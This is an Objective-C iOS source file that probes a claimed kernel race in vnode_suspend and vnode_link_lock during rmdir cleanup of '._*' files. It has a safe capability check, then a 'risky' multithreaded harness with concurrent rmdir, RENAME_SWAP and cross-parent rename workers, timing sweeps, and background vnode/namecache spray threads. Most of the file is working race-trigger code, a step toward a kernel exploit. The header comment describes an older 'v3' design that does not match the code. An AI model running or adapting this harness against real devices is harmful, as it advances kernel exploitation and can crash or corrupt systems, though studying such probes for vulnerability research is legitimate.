// ProbeVNLink.m
//
// vnode_link_lock / vnode_suspend protocol probe - CVE-2026-132409 candidate
// (iOS 27.3 VFS rework: VL_SUSPENDED wait in vnode_link_lock, stricter
//  vnode_suspend returning EBUSY, vnode_drain_with_timeout, v_owner handling).
//
// Old (27.0.1 / 27.2) code in rmdir_remove_orphaned_appleDouble() inlines
// vnode_suspend() as:
//
//     if (unlocked v_lflag & VL_SUSPENDED) -> *restart_flag=1; return EBUSY;
//     spin_lock(v_lock);
//     if (v_owner == NULL) { v_lflag |= VL_SUSPENDED; v_owner = current; }
//     unlock;
//     return 0;            <-- when v_owner != NULL it silently returns SUCCESS
//
// Two threads calling rmdir(2) on the SAME directory (only "._*" entries, so
// both first get ENOTEMPTY) can both pass the unlocked VL_SUSPENDED check:
// thread A sets v_owner=A; thread B then sees v_owner != NULL, skips setting
// VL_SUSPENDED, yet still returns 0 and runs VNOP_OPEN / VNOP_READDIR /
// unlink1("._*") / VNOP_CLOSE + retry VNOP_RMDIR concurrently WITHOUT holding
// the suspension. 27.3 makes vnode_suspend return EBUSY(0x10) on
// VL_SUSPENDED|VL_DRAIN|VL_TERMINATE or v_owner != NULL (caller sets
// restart_flag and retries after tsleep("rm AD",1)), and makes
// vnode_link_lock sleep on &vp->v_iocount ("vnode_link_lock_suspended") while
// VL_SUSPENDED is set (and vnode_suspend waits on VE_LINKCHANGE).
//
// ProbeVNLink()      : safe, single-threaded capability check.
// ProbeVNLinkRace()  : risky, v3.
//   Phase 0 (control): 6 threads concurrently rmdir() an EMPTY directory.
//                      Checks whether APFS ever returns 0 to >=2 callers on its
//                      own (idempotent re-rmdir); expected multi-ok = 0.
//   Phase 1 (control): 6 threads concurrently rmdir() a directory containing a
//                      normal file (must all get ENOTEMPTY).
//   Phase 2 (main)   : every epoch rebuilds D with K "._*" files, then releases
//                      8 rmdir(D) workers and 2 rename workers together.
//                      Rename workers do rename(D,D2) then rename(D2,D): this
//                      makes vnode_link_lock(D) race with the orphan-cleanup
//                      vnode_suspend(D) that 27.3 now mutually excludes.
//                      Flags epochs where rmdir() returned 0 for >=2 workers,
//                      or where a rename and an rmdir on the same vnode both
//                      succeeded, or where a rename-back and rmdir both
//                      succeeded. Flags a hang with a watchdog.
//
// Everything happens inside the app's own Documents directory.

#import <Foundation/Foundation.h>
#import <pthread.h>
#import <unistd.h>
#import <fcntl.h>
#import <errno.h>
#import <limits.h>
#import <stdio.h>
#import <string.h>
#import <stdlib.h>
#import <stdint.h>
#import <stdatomic.h>
#import <sys/stat.h>
#import <time.h>
#import "ProbeLog.h"
#import "Probes.h"

#ifndef O_UNIQUE
#define O_UNIQUE 0x00002000
#endif
#ifndef ENOTCAPABLE
#define ENOTCAPABLE 93
#endif

// ---- shared helpers -------------------------------------------------------

static double vnl_now(void) {
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return (double)ts.tv_sec + (double)ts.tv_nsec / 1e9;
}

static int vnl_create(const char *path, size_t bytes) {
    int fd = open(path, O_CREAT | O_RDWR | O_TRUNC, 0600);
    if (fd < 0) return -1;
    if (bytes) {
        char buf[64];
        memset(buf, 'A', sizeof buf);
        size_t off = 0;
        while (off < bytes) {
            size_t n = (bytes - off) < sizeof buf ? (bytes - off) : sizeof buf;
            if (write(fd, buf, n) != (ssize_t)n) break;
            off += n;
        }
    }
    close(fd);
    return 0;
}

static int vnl_fill_orphans(const char *dir, int count) {
    char p[PATH_MAX];
    for (int i = 0; i < count; i++) {
        snprintf(p, sizeof p, "%s/._f%03d", dir, i);
        if (vnl_create(p, 1) != 0) return -1;
    }
    return 0;
}

static void vnl_wipe_orphans(const char *dir, int count) {
    char p[PATH_MAX];
    for (int i = 0; i < count; i++) {
        snprintf(p, sizeof p, "%s/._f%03d", dir, i);
        unlink(p);
    }
    rmdir(dir);
}

// ---- safe capability probe ------------------------------------------------

void ProbeVNLink(void) {
    NSArray *docs = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES);
    if (!docs.count) { [[ProbeLog shared] log:@"vnlink: no Documents"]; return; }
    NSString *base = [docs[0] stringByAppendingPathComponent:@"vnlink_cap"];
    NSFileManager *fm = [NSFileManager defaultManager];
    [fm removeItemAtPath:base error:nil];
    [fm createDirectoryAtPath:base withIntermediateDirectories:YES attributes:nil error:nil];

    const char *b = base.UTF8String;
    char dirA[PATH_MAX], dirB[PATH_MAX], dirC[PATH_MAX], fileF[PATH_MAX];
    snprintf(dirA, sizeof dirA, "%s/ad", b);
    snprintf(dirB, sizeof dirB, "%s/ctl", b);
    snprintf(dirC, sizeof dirC, "%s/uq", b);
    snprintf(fileF, sizeof fileF, "%s/f", b);

    // --- A: rmdir on a dir containing only "._*" files (orphan appleDouble cleanup)
    mkdir(dirA, 0700);
    vnl_fill_orphans(dirA, 4);
    errno = 0;
    double t0 = vnl_now();
    int rA = rmdir(dirA);
    double dtA = (vnl_now() - t0) * 1e6;
    int eA = errno;
    BOOL existsA = (access(dirA, F_OK) == 0);
    [[ProbeLog shared] log:@"vnlink: A orphan-rmdir -> ret=%d errno=%d(%s) exists=%d  (%.0f us)",
        rA, eA, strerror(eA), existsA ? 1 : 0, dtA];
    if (rA == 0 && !existsA) {
        [[ProbeLog shared] log:@"vnlink: A PATH HIT - orphan appleDouble cleanup ran (vnode_suspend + unlink1 + retry rmdir)"];
    } else if (eA == ENOTEMPTY) {
        [[ProbeLog shared] log:@"vnlink: A NOT HIT - rmdir returned ENOTEMPTY, appleDouble cleanup did not remove the files on this volume"];
    } else {
        [[ProbeLog shared] log:@"vnlink: A unexpected result - inspect before racing"];
    }
    if (existsA) vnl_wipe_orphans(dirA, 4);

    // --- B: control - normal file, rmdir must stay ENOTEMPTY
    mkdir(dirB, 0700);
    char nb[PATH_MAX];
    snprintf(nb, sizeof nb, "%s/normal.txt", dirB);
    vnl_create(nb, 1);
    errno = 0;
    int rB = rmdir(dirB);
    int eB = errno;
    [[ProbeLog shared] log:@"vnlink: B control-rmdir(normal file) -> ret=%d errno=%d(%s) (expect -1/66)",
        rB, eB, strerror(eB)];
    unlink(nb); rmdir(dirB);

    // --- C: O_UNIQUE capability on the directory
    mkdir(dirC, 0700);
    errno = 0;
    int fdC = open(dirC, O_RDONLY | O_UNIQUE);
    int eC = errno;
    if (fdC >= 0) {
        [[ProbeLog shared] log:@"vnlink: C open(dir, O_UNIQUE) -> fd=%d (vnode_hasmultipath EARLY-OUT for VDIR; dir link_lock not reached by this route)", fdC];
        close(fdC);
    } else {
        [[ProbeLog shared] log:@"vnlink: C open(dir, O_UNIQUE) -> -1 errno=%d(%s)%s",
            eC, strerror(eC), eC == ENOTCAPABLE ? "  [ENOTCAPABLE = vnode_hasmultipath reached vnode_link_lock on the dir]" : ""];
    }
    rmdir(dirC);

    // --- D: O_UNIQUE on a regular file (always goes through vnode_link_lock)
    vnl_create(fileF, 1);
    errno = 0;
    int fdD = open(fileF, O_RDONLY | O_UNIQUE);
    int eD = errno;
    [[ProbeLog shared] log:@"vnlink: D open(file, O_UNIQUE) -> %s errno=%d(%s) (regular file: hasmultipath always takes vnode_link_lock)",
        fdD >= 0 ? "ok" : "-1", eD, strerror(eD)];
    if (fdD >= 0) close(fdD);

    [fm removeItemAtPath:base error:nil];
    [[ProbeLog shared] log:@"vnlink: capability done"];
}

// ---- risky v6 probe: dual rmdir + swap, cross-parent rename, vnode spray ---

#ifndef RENAME_SWAP
#define RENAME_SWAP 0x00000002
#endif

#define V6_ORPHANS        16
#define V6_DELAY_COUNT    14
static const int v6_delays_us[V6_DELAY_COUNT] = {
    0, 5, 10, 15, 20, 30, 40, 50, 65, 80, 100, 130, 160, 200
};
#define V6A_SECS          16.0
#define V6B_SECS          14.0
#define V6_DONE_TIMEOUT   2.0
#define V6_SPRAY_THREADS  2

static char g_v6_dirD[PATH_MAX];
static char g_v6_dirE[PATH_MAX];
static char g_v6_p1[PATH_MAX];
static char g_v6_p2[PATH_MAX];
static char g_v6_xdir[PATH_MAX];
static char g_v6_xdir2[PATH_MAX];
static char g_v6_spray_base[PATH_MAX];

static atomic_int g_v6_spray_stop;  // stops background spray threads
static atomic_int g_v6_wstop;       // stops phase workers
static atomic_int g_v6_go;
static atomic_int g_v6_done;
static atomic_int g_v6_delay_us;
static atomic_int g_v6_rc;

static atomic_int g_v6_rmD_ok, g_v6_rmD_enoent, g_v6_rmD_other;
static atomic_int g_v6_rmE_ok, g_v6_rmE_enoent, g_v6_rmE_other;
static atomic_int g_v6_sw_ok, g_v6_sw_enoent, g_v6_sw_other;
static atomic_int g_v6_xren_ok, g_v6_xren_enoent, g_v6_xren_other;

static void v6_reset_phase(void) {
    atomic_store(&g_v6_wstop, 0);
    atomic_store(&g_v6_go, 0);
    atomic_store(&g_v6_done, 0);
    atomic_store(&g_v6_delay_us, 0);
    atomic_store(&g_v6_rc, 0);
}

static void v6_reset_epoch_counters(void) {
    atomic_store(&g_v6_rmD_ok, 0); atomic_store(&g_v6_rmD_enoent, 0); atomic_store(&g_v6_rmD_other, 0);
    atomic_store(&g_v6_rmE_ok, 0); atomic_store(&g_v6_rmE_enoent, 0); atomic_store(&g_v6_rmE_other, 0);
    atomic_store(&g_v6_sw_ok, 0); atomic_store(&g_v6_sw_enoent, 0); atomic_store(&g_v6_sw_other, 0);
    atomic_store(&g_v6_xren_ok, 0); atomic_store(&g_v6_xren_enoent, 0); atomic_store(&g_v6_xren_other, 0);
}

static void v6_busy_wait_us(int us) {
    if (us <= 0) return;
    double end = vnl_now() + (double)us / 1e6;
    while (vnl_now() < end) { }
}

static void *v6_rmdir_worker(void *arg) {
    int which = (int)(intptr_t)arg;
    const char *path = which ? g_v6_dirE : g_v6_dirD;
    int last = 0;
    for (;;) {
        int g = atomic_load(&g_v6_go);
        if (g == last) {
            if (atomic_load(&g_v6_wstop)) break;
            usleep(30);
            continue;
        }
        last = g;
        int d = atomic_load(&g_v6_delay_us);
        if (d > 0) v6_busy_wait_us(d);
        errno = 0;
        int rr = rmdir(path);
        int ee = errno;
        if (which == 0) {
            if (rr == 0) atomic_fetch_add(&g_v6_rmD_ok, 1);
            else if (ee == ENOENT) atomic_fetch_add(&g_v6_rmD_enoent, 1);
            else { atomic_fetch_add(&g_v6_rmD_other, 1); atomic_store(&g_v6_rc, ee); }
        } else {
            if (rr == 0) atomic_fetch_add(&g_v6_rmE_ok, 1);
            else if (ee == ENOENT) atomic_fetch_add(&g_v6_rmE_enoent, 1);
            else { atomic_fetch_add(&g_v6_rmE_other, 1); atomic_store(&g_v6_rc, ee); }
        }
        atomic_fetch_add(&g_v6_done, 1);
    }
    return NULL;
}

static void *v6_swap_worker(void *arg) {
    (void)arg;
    int last = 0;
    for (;;) {
        int g = atomic_load(&g_v6_go);
        if (g == last) {
            if (atomic_load(&g_v6_wstop)) break;
            usleep(30);
            continue;
        }
        last = g;
        errno = 0;
        int rr = renamex_np(g_v6_dirD, g_v6_dirE, RENAME_SWAP);
        int ee = errno;
        if (rr == 0) atomic_fetch_add(&g_v6_sw_ok, 1);
        else if (ee == ENOENT) atomic_fetch_add(&g_v6_sw_enoent, 1);
        else { atomic_fetch_add(&g_v6_sw_other, 1); atomic_store(&g_v6_rc, ee); }
        atomic_fetch_add(&g_v6_done, 1);
    }
    return NULL;
}

static void *v6_xrename_worker(void *arg) {
    (void)arg;
    int last = 0;
    for (;;) {
        int g = atomic_load(&g_v6_go);
        if (g == last) {
            if (atomic_load(&g_v6_wstop)) break;
            usleep(30);
            continue;
        }
        last = g;
        errno = 0;
        int rr = rename(g_v6_xdir, g_v6_xdir2);
        int ee = errno;
        if (rr == 0) atomic_fetch_add(&g_v6_xren_ok, 1);
        else if (ee == ENOENT) atomic_fetch_add(&g_v6_xren_enoent, 1);
        else { atomic_fetch_add(&g_v6_xren_other, 1); atomic_store(&g_v6_rc, ee); }
        atomic_fetch_add(&g_v6_done, 1);
    }
    return NULL;
}

static int v6_exists(const char *p) {
    struct stat st;
    return stat(p, &st) == 0;
}

static void *v6_spray_worker(void *arg) {
    int id = (int)(intptr_t)arg;
    char base[PATH_MAX], p1[PATH_MAX], p2[PATH_MAX], f1[PATH_MAX];
    snprintf(base, sizeof base, "%s/s%d", g_v6_spray_base, id);
    mkdir(base, 0700);
    unsigned n = (unsigned)id * 17u + 1u;
    for (;;) {
        if (atomic_load(&g_v6_spray_stop)) break;
        for (int k = 0; k < 8; k++) {
            n = n * 1103515245u + 12345u;
            int a = (int)((n >> 16) & 0x1f);
            snprintf(p1, sizeof p1, "%s/a%02d", base, a);
            snprintf(p2, sizeof p2, "%s/b%02d", base, a);
            snprintf(f1, sizeof f1, "%s/f%02d", base, a);
            mkdir(p1, 0700);
            int fd = open(f1, O_CREAT | O_RDWR | O_TRUNC, 0600);
            if (fd >= 0) { write(fd, "x", 1); close(fd); }
            rename(p1, p2);
            rename(p2, p1);
            unlink(f1);
            rmdir(p1);
            rmdir(p2);
        }
        usleep(20);
    }
    return NULL;
}

void ProbeVNLinkRace(void) {
    NSArray *docs = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES);
    if (!docs.count) { [[ProbeLog shared] log:@"vnrace6: no Documents"]; return; }
    NSString *base = [docs[0] stringByAppendingPathComponent:@"vnlink_race6"];
    NSFileManager *fm = [NSFileManager defaultManager];
    [fm removeItemAtPath:base error:nil];
    [fm createDirectoryAtPath:base withIntermediateDirectories:YES attributes:nil error:nil];

    snprintf(g_v6_spray_base, sizeof g_v6_spray_base, "%s/spray", base.UTF8String);
    mkdir(g_v6_spray_base, 0700);
    snprintf(g_v6_dirD, sizeof g_v6_dirD, "%s/d", base.UTF8String);
    snprintf(g_v6_dirE, sizeof g_v6_dirE, "%s/e", base.UTF8String);
    snprintf(g_v6_p1, sizeof g_v6_p1, "%s/p1", base.UTF8String);
    snprintf(g_v6_p2, sizeof g_v6_p2, "%s/p2", base.UTF8String);
    snprintf(g_v6_xdir, sizeof g_v6_xdir, "%s/p1/d", base.UTF8String);
    snprintf(g_v6_xdir2, sizeof g_v6_xdir2, "%s/p2/d2", base.UTF8String);

    [[ProbeLog shared] log:@"vnrace6: start (v6) dual-rmdir+swap, cross-parent rename, background vnode/namecache spray"];

    atomic_store(&g_v6_spray_stop, 0);
    pthread_t spray[V6_SPRAY_THREADS];
    int spray_n = 0;
    for (int i = 0; i < V6_SPRAY_THREADS; i++) {
        if (pthread_create(&spray[i], NULL, v6_spray_worker, (void *)(intptr_t)i) == 0) spray_n++;
    }
    [[ProbeLog shared] log:@"vnrace6: background spray threads=%d", spray_n];

    // ================= Phase A: rmdir(D) + rmdir(E) + swap(D<->E) ============
    {
        [[ProbeLog shared] log:@"vnrace6: phaseA 2 rmdir workers(D,E) + 1 swap, delay-sweep, orphans=%d max=%.0fs",
            V6_ORPHANS, V6A_SECS];
        v6_reset_phase();
        v6_reset_epoch_counters();
        pthread_t thD, thE, thS;
        int rD = (pthread_create(&thD, NULL, v6_rmdir_worker, (void *)(intptr_t)0) == 0);
        int rE = (pthread_create(&thE, NULL, v6_rmdir_worker, (void *)(intptr_t)1) == 0);
        int sw = (pthread_create(&thS, NULL, v6_swap_worker, NULL) == 0);
        int total = rD + rE + sw;
        int epoch = 0, aborted = 0, stall = 0;
        int bothD_E_ok = 0, all3_ok = 0, swap_ok_epochs = 0;
        int logged = 0, logged_unexp = 0;
        long t_rmD_ok = 0, t_rmE_ok = 0, t_rmD_eno = 0, t_rmE_eno = 0, t_sw_ok = 0, t_sw_eno = 0;
        int d_epochs[V6_DELAY_COUNT] = {0}, d_both[V6_DELAY_COUNT] = {0},
            d_all3[V6_DELAY_COUNT] = {0}, d_swap[V6_DELAY_COUNT] = {0};
        double t0 = vnl_now(), tlast = t0;
        while (total > 0) {
            double now = vnl_now();
            if (now - t0 >= V6A_SECS) break;
            vnl_wipe_orphans(g_v6_dirD, V6_ORPHANS);
            vnl_wipe_orphans(g_v6_dirE, V6_ORPHANS);
            mkdir(g_v6_dirD, 0700); vnl_fill_orphans(g_v6_dirD, V6_ORPHANS);
            mkdir(g_v6_dirE, 0700); vnl_fill_orphans(g_v6_dirE, V6_ORPHANS);
            v6_reset_epoch_counters();
            int di = epoch % V6_DELAY_COUNT;
            int delay = v6_delays_us[di];
            atomic_store(&g_v6_delay_us, delay);
            atomic_store(&g_v6_done, 0);
            epoch++;
            double tg = vnl_now();
            atomic_store(&g_v6_go, epoch);
            while (atomic_load(&g_v6_done) < total && (vnl_now() - tg) < V6_DONE_TIMEOUT) usleep(100);
            double dur = (vnl_now() - tg) * 1e6;
            if (atomic_load(&g_v6_done) < total) {
                [[ProbeLog shared] log:@"vnrace6: phaseA STALL epoch=%d done=%d/%d delay=%dus after %.1fs",
                    epoch, atomic_load(&g_v6_done), total, delay, V6_DONE_TIMEOUT];
                stall = 1; aborted = 1; break;
            }
            int d_ok = atomic_load(&g_v6_rmD_ok);
            int d_no = atomic_load(&g_v6_rmD_enoent);
            int d_ot = atomic_load(&g_v6_rmD_other);
            int e_ok = atomic_load(&g_v6_rmE_ok);
            int e_no = atomic_load(&g_v6_rmE_enoent);
            int e_ot = atomic_load(&g_v6_rmE_other);
            int s_ok = atomic_load(&g_v6_sw_ok);
            int s_no = atomic_load(&g_v6_sw_enoent);
            int s_ot = atomic_load(&g_v6_sw_other);
            int rcerr = atomic_load(&g_v6_rc);
            t_rmD_ok += d_ok; t_rmE_ok += e_ok; t_rmD_eno += d_no; t_rmE_eno += e_no;
            t_sw_ok += s_ok; t_sw_eno += s_no;
            d_epochs[di]++;
            if (s_ok) { swap_ok_epochs++; d_swap[di]++; }
            if (d_ok >= 1 && e_ok >= 1) { bothD_E_ok++; d_both[di]++; }
            if (d_ok >= 1 && e_ok >= 1 && s_ok >= 1) { all3_ok++; d_all3[di]++; }
            if (d_ok >= 1 && e_ok >= 1 && s_ok >= 1) {
                if (logged < 20) {
                    logged++;
                    [[ProbeLog shared] log:@"vnrace6: phaseA ALL3-OK epoch=%d delay=%dus rmD_ok=%d rmE_ok=%d sw_ok=%d exists{D=%d,E=%d} dur=%.0fus",
                        epoch, delay, d_ok, e_ok, s_ok,
                        v6_exists(g_v6_dirD), v6_exists(g_v6_dirE), dur];
                }
            } else if ((d_ot || e_ot || s_ot) && logged_unexp < 20) {
                logged_unexp++;
                [[ProbeLog shared] log:@"vnrace6: phaseA UNEXPECTED epoch=%d delay=%dus rmD{ok=%d,eno=%d,ot=%d} rmE{ok=%d,eno=%d,ot=%d} sw{ok=%d,eno=%d,ot=%d} rc=%d",
                    epoch, delay, d_ok, d_no, d_ot, e_ok, e_no, e_ot, s_ok, s_no, s_ot, rcerr];
            }
            if (epoch <= 4) {
                [[ProbeLog shared] log:@"vnrace6: phaseA sample epoch=%d delay=%dus rmD{ok=%d,eno=%d} rmE{ok=%d,eno=%d} sw{ok=%d,eno=%d} exists{D=%d,E=%d} dur=%.0fus",
                    epoch, delay, d_ok, d_no, e_ok, e_no, s_ok, s_no,
                    v6_exists(g_v6_dirD), v6_exists(g_v6_dirE), dur];
            }
            vnl_wipe_orphans(g_v6_dirD, V6_ORPHANS);
            vnl_wipe_orphans(g_v6_dirE, V6_ORPHANS);
            double tl = vnl_now();
            if (tl - tlast >= 5.0) {
                tlast = tl;
                [[ProbeLog shared] log:@"vnrace6: phaseA t=%.0fs epoch=%d swap_ok=%d bothD_E=%d all3=%d tot{rmD_ok=%ld,rmE_ok=%ld,sw_ok=%ld,sw_eno=%ld}",
                    tl - t0, epoch, swap_ok_epochs, bothD_E_ok, all3_ok,
                    t_rmD_ok, t_rmE_ok, t_sw_ok, t_sw_eno];
            }
        }
        atomic_store(&g_v6_wstop, 1);
        if (!aborted && total > 0) {
            if (rD) pthread_join(thD, NULL);
            if (rE) pthread_join(thE, NULL);
            if (sw) pthread_join(thS, NULL);
        } else if (aborted) {
            [[ProbeLog shared] log:@"vnrace6: phaseA stall path - not joining stuck threads"];
        }
        [[ProbeLog shared] log:@"vnrace6: phaseA done epochs=%d swap_ok=%d bothD_E=%d all3=%d stalled=%d tot{rmD_ok=%ld,rmE_ok=%ld,rmD_eno=%ld,rmE_eno=%ld,sw_ok=%ld,sw_eno=%ld}",
            epoch, swap_ok_epochs, bothD_E_ok, all3_ok, stall,
            t_rmD_ok, t_rmE_ok, t_rmD_eno, t_rmE_eno, t_sw_ok, t_sw_eno];
        for (int i = 0; i < V6_DELAY_COUNT; i++) {
            if (d_epochs[i]) [[ProbeLog shared] log:@"vnrace6: phaseA delay=%dus epochs=%d swap_ok=%d bothD_E=%d all3=%d",
                v6_delays_us[i], d_epochs[i], d_swap[i], d_both[i], d_all3[i]];
        }
    }

    // ================= Phase B: rmdir(p1/d) vs cross-parent rename(p1/d -> p2/d2)
    {
        [[ProbeLog shared] log:@"vnrace6: phaseB 1 rmdir(p1/d) vs 1 rename(p1/d -> p2/d2) delay-sweep orphans=%d max=%.0fs",
            V6_ORPHANS, V6B_SECS];
        // reuse rmdir worker (arg 0) with g_v6_dirD repointed to p1/d
        strlcpy(g_v6_dirD, g_v6_xdir, sizeof g_v6_dirD);
        v6_reset_phase();
        v6_reset_epoch_counters();
        pthread_t rth, xth;
        int rs = (pthread_create(&rth, NULL, v6_rmdir_worker, (void *)(intptr_t)0) == 0);
        int xs = (pthread_create(&xth, NULL, v6_xrename_worker, NULL) == 0);
        int total = rs + xs;
        int epoch = 0, aborted = 0, stall = 0;
        int both_ok = 0, rm_wins = 0, ren_wins = 0, neither = 0;
        int logged = 0, logged_unexp = 0;
        long tot_rm_ok = 0, tot_rm_eno = 0, tot_rm_ot = 0, tot_ren_ok = 0, tot_ren_eno = 0, tot_ren_ot = 0;
        int d_epochs[V6_DELAY_COUNT] = {0}, d_rm[V6_DELAY_COUNT] = {0},
            d_ren[V6_DELAY_COUNT] = {0}, d_both[V6_DELAY_COUNT] = {0};
        double t0 = vnl_now(), tlast = t0;
        while (total > 0) {
            double now = vnl_now();
            if (now - t0 >= V6B_SECS) break;
            vnl_wipe_orphans(g_v6_xdir, V6_ORPHANS);
            vnl_wipe_orphans(g_v6_xdir2, V6_ORPHANS);
            mkdir(g_v6_p1, 0700);
            mkdir(g_v6_p2, 0700);
            mkdir(g_v6_xdir, 0700);
            vnl_fill_orphans(g_v6_xdir, V6_ORPHANS);
            v6_reset_epoch_counters();
            int di = epoch % V6_DELAY_COUNT;
            int delay = v6_delays_us[di];
            atomic_store(&g_v6_delay_us, delay);
            atomic_store(&g_v6_done, 0);
            epoch++;
            double tg = vnl_now();
            atomic_store(&g_v6_go, epoch);
            while (atomic_load(&g_v6_done) < total && (vnl_now() - tg) < V6_DONE_TIMEOUT) usleep(100);
            double dur = (vnl_now() - tg) * 1e6;
            if (atomic_load(&g_v6_done) < total) {
                [[ProbeLog shared] log:@"vnrace6: phaseB STALL epoch=%d done=%d/%d delay=%dus after %.1fs",
                    epoch, atomic_load(&g_v6_done), total, delay, V6_DONE_TIMEOUT];
                stall = 1; aborted = 1; break;
            }
            int rmo = atomic_load(&g_v6_rmD_ok);
            int rmno = atomic_load(&g_v6_rmD_enoent);
            int rmot = atomic_load(&g_v6_rmD_other);
            int rnok = atomic_load(&g_v6_xren_ok);
            int rnno = atomic_load(&g_v6_xren_enoent);
            int rnot = atomic_load(&g_v6_xren_other);
            int rcerr = atomic_load(&g_v6_rc);
            tot_rm_ok += rmo; tot_rm_eno += rmno; tot_rm_ot += rmot;
            tot_ren_ok += rnok; tot_ren_eno += rnno; tot_ren_ot += rnot;
            d_epochs[di]++;
            if (rmo) d_rm[di]++;
            if (rnok) d_ren[di]++;
            if (rmo >= 1 && rnok >= 1) {
                both_ok++; d_both[di]++;
                if (logged < 20) {
                    logged++;
                    [[ProbeLog shared] log:@"vnrace6: phaseB BOTH-OK epoch=%d delay=%dus rm_ok=%d rm_eno=%d ren_ok=%d ren_eno=%d exists{p1d=%d,p2d2=%d} dur=%.0fus",
                        epoch, delay, rmo, rmno, rnok, rnno,
                        v6_exists(g_v6_xdir), v6_exists(g_v6_xdir2), dur];
                }
            } else if (rmo >= 1 && rnok == 0) {
                rm_wins++;
            } else if (rmo == 0 && rnok >= 1) {
                ren_wins++;
            } else {
                neither++;
            }
            if ((rmot || rnot) && logged_unexp < 20) {
                logged_unexp++;
                [[ProbeLog shared] log:@"vnrace6: phaseB UNEXPECTED epoch=%d delay=%dus rm{ok=%d,eno=%d,ot=%d} ren{ok=%d,eno=%d,ot=%d} rc=%d",
                    epoch, delay, rmo, rmno, rmot, rnok, rnno, rnot, rcerr];
            }
            if (epoch <= 4) {
                [[ProbeLog shared] log:@"vnrace6: phaseB sample epoch=%d delay=%dus rm{ok=%d,eno=%d} ren{ok=%d,eno=%d} exists{p1d=%d,p2d2=%d} dur=%.0fus",
                    epoch, delay, rmo, rmno, rnok, rnno,
                    v6_exists(g_v6_xdir), v6_exists(g_v6_xdir2), dur];
            }
            vnl_wipe_orphans(g_v6_xdir, V6_ORPHANS);
            vnl_wipe_orphans(g_v6_xdir2, V6_ORPHANS);
            double tl = vnl_now();
            if (tl - tlast >= 5.0) {
                tlast = tl;
                [[ProbeLog shared] log:@"vnrace6: phaseB t=%.0fs epoch=%d rm_wins=%d ren_wins=%d both=%d neither=%d tot{rm_ok=%ld,ren_ok=%ld}",
                    tl - t0, epoch, rm_wins, ren_wins, both_ok, neither, tot_rm_ok, tot_ren_ok];
            }
        }
        atomic_store(&g_v6_wstop, 1);
        if (!aborted && total > 0) {
            if (rs) pthread_join(rth, NULL);
            if (xs) pthread_join(xth, NULL);
        } else if (aborted) {
            [[ProbeLog shared] log:@"vnrace6: phaseB stall path - not joining stuck threads"];
        }
        [[ProbeLog shared] log:@"vnrace6: phaseB done epochs=%d rm_wins=%d ren_wins=%d both=%d neither=%d stalled=%d tot_rm{ok=%ld,eno=%ld,ot=%ld} tot_ren{ok=%ld,eno=%ld,ot=%ld}",
            epoch, rm_wins, ren_wins, both_ok, neither, stall,
            tot_rm_ok, tot_rm_eno, tot_rm_ot, tot_ren_ok, tot_ren_eno, tot_ren_ot];
        for (int i = 0; i < V6_DELAY_COUNT; i++) {
            if (d_epochs[i]) [[ProbeLog shared] log:@"vnrace6: phaseB delay=%dus epochs=%d rm_ok=%d ren_ok=%d both=%d",
                v6_delays_us[i], d_epochs[i], d_rm[i], d_ren[i], d_both[i]];
        }
    }

    atomic_store(&g_v6_spray_stop, 1);
    for (int i = 0; i < spray_n; i++) pthread_join(spray[i], NULL);
    [fm removeItemAtPath:base error:nil];
}
